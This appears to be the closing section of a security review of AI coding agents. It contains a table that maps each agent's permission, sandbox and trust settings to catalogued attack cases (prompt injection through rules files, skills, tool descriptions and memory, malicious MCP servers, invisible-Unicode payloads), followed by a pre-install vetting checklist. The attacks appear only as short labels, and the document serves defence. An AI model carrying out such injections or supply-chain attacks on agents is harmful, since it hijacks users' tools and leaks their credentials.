**Cursor** (12 cells, 7 checked)|Run modes; `.cursor/permissions.json`, `sandbox.json`; workspace trust (off); `hooks.json` (`failClosed` false); Claude-hook import (on); team MCP and extension allowlists. No hook sandbox. Docs: an:agent/security/run-modes.md an:reference/permissions.md|**S3** tasks.json folderOpen, 54136, 54135. **L10** shared Google, Fetch-MCP README, AgentFlayer: Jira, Rules File, AIShellJack: rules, ToxicSkills: 76, add tool, calculator text, PR dep, Miasma worm, fake Solidity, GlassWorm: invisible-Unicode, imports by. **N7** terminal reads, 54132, 61589, 49150, WhatsApp sleeper, desc. swapped, ToxicSkills: 76, tampered Claude, imports by. **U10** 61592, 64109, 54131, 54130, 61590, 59944, 64107, 64108, 32018, Miasma worm, 6514, tampered Claude, fake Solidity, GlassWorm: invisible-Unicode.
**Gemini CLI** (12 cells, 11 checked)|`general.defaultApprovalMode`; `security.disableYoloMode` (false); policy rules; `security.folderTrust.enabled`; `--sandbox` (off); `mcp.allowed/excluded`; `mcpServers.<n>.trust`. No hook sandbox. Docs: ba:reference/configuration.md ba:reference/policy-engine.md|**S6** context file, 13745, 12537, symbiotic-gemini-cli-security-. **L12** context file, 12537, IDE-ext install, .env/settings loaded, 85259. **N5** 13745, 85259, .env/settings loaded. **U3** symbiotic-gemini-cli-security-, IDE-ext install.
**Windsurf / Cascade** (12 cells, 5 checked)|Restricted Mode; team autonomy ceiling and command lists; CLI `permissions`; `--sandbox`, `sandbox.allowed_domains`; team MCP and extension allowlists. No hook sandbox. Docs: al:overview.md ak:desktop/controls.md|**S2** 36730, source comment. **L24** HalluSquatting: invented, 62353, desc. text, ToolLeak: schema, source comment, read_url egress, Unicode Tag, 36730, Importer Syndrome, 13323, 4983, Count Dooku, evil-twin exts, unclaimed recommended. **N10** source comment, 62353, GhostApproval: symlink, Importer Syndrome, Count Dooku, SpAIware: memory, 30615, 13323, 4983. **B2** 81376, MCP Marketplace. **U12** jscrambler npm, 45539, image URL, evil-twin exts, 30615, WhiteCobra counterfeit, Checkmarx exts.
**Cline** (11 cells, 5 checked)|Auto Approve toggles; YOLO Mode; CLI `--auto-approve` (true); MCP `disabled`, `autoApprove`; enterprise `allowedMCPServers`. No workspace trust or hook sandbox. Docs: aj:features/auto-approve.md aj:cli/cli-reference.md|**L4** 44211, repo content. **N3** 59723, stolen npm. **B1** kanban runCommand. **U1** repo content.
**OpenCode** (12 cells, 11 checked)|`permissions` allow, ask, deny (base allows all); `external_directory`; `policies`; `OPENCODE_DISABLE_PROJECT_CONFIG`; pinned plugins; `OPENCODE_SERVER_PASSWORD`. No sandbox or trust prompt. Docs: aw:permissions/ aw:policies/|**S5** repo MCP, repo skill, plugin replaces, MCP OAuth. **L12** repo skill, plugin hook, "safety guard", memory files, repo MCP, plugin replaces, npm package, 22812, serve: cross-site. **N6** repo MCP, 22812, plugin replaces, npm package, MCP OAuth. **B4** 22812, 22813, serve: cross-site, MCP OAuth. **U1** opencode-issue-5894-batch.
**GitHub Copilot** (12 cells, 9 checked)|Workspace Trust (on); `chat.tools.global.autoApprove`; CLI `--allow-tool`, `--deny-tool`; `chat.mcp.access`; `chat.agent.sandbox.enabled` (off); `extensions.allowed`. No hook sandbox. Docs: af:editing/workspaces/workspace-trust af:agents/run/approvals|**S6** TIP: desc, TIP: fake, TIP: output-format. **L13** Rules File, AIShellJack: rules, 53773, Trivy ext.

No defence cells exist for the other agents of section 1.

## 5. Pre-install checklist (one page)

1. **Stage, do not open.** Fetch the exact release, install scripts off; record publisher, full ID, registry, version, commit, SHA-256. No agent or editor opens the folder yet (key C runs on open).
2. **Version floor.** Fetch the vendor advisory lists today; agent, SDKs and MCP servers at or above the floor (GAP row); note cases with no fix.
3. **Identity.** PROV-01/08, PROV-05, PROV-06; PROV-02/03 pinned by commit or exact version.
4. **Bytes.** PROV-04/07, MCP-06: hashes equal the reviewed record, or the record starts now.
5. **Instructions, escaped.** INS-01..04 on every skill, rule, instruction file and tool description; INS-05 inventory; INS-06/07 by hand.
6. **What runs by itself.** EXEC-01 tasks, EXEC-02 hooks, EXEC-04 MCP launchers, EXEC-11 Git config, EXEC-03 install scripts: each has a stated purpose or is removed.
7. **Grants.** EXEC-05/08/09, SKILL-01, EXEC-16, EXEC-07: no whole-tool or whole-server allows, interpreter wildcards, auto-approve switches or hooks that approve.
8. **Data paths.** EXEC-10 endpoints, EXEC-12 credential reads, EXEC-13 outside writes, EXEC-15 destinations, EXEC-14 fetched or decoded code.
9. **MCP.** Capture `tools/list`; MCP-01/02/03, INS-08; MCP-07/08; keep the capture for MCP-04.
10. **Sandbox.** SBX-01 to 10 always; 11 to 21 for hooks and MCP servers.
11. **Install narrow.** Manual approvals, sandbox and workspace trust on, project MCP servers not auto-enabled, deny rules for credential paths, managed allowlists (section 4).
12. **Record and reopen.** Reviewer, date, versions, hashes, hits, decision; review again on any update, new tool list, new file under steps 5 or 6, or new advisory.

Reject on: a hidden instruction; an unexplained credential read or outbound request; a write to agent settings; a hook or setting that approves for the user; a publisher or hash mismatch.

**What is missing.** Private reports and anything after 2026-12-05. The 66 open leads. Advisory lists outside GitHub (OpenAI, Microsoft, Google) were not swept. Defence verdicts cover 189 case-control pairs, a minority of the cases. Nothing here was run against a live agent.
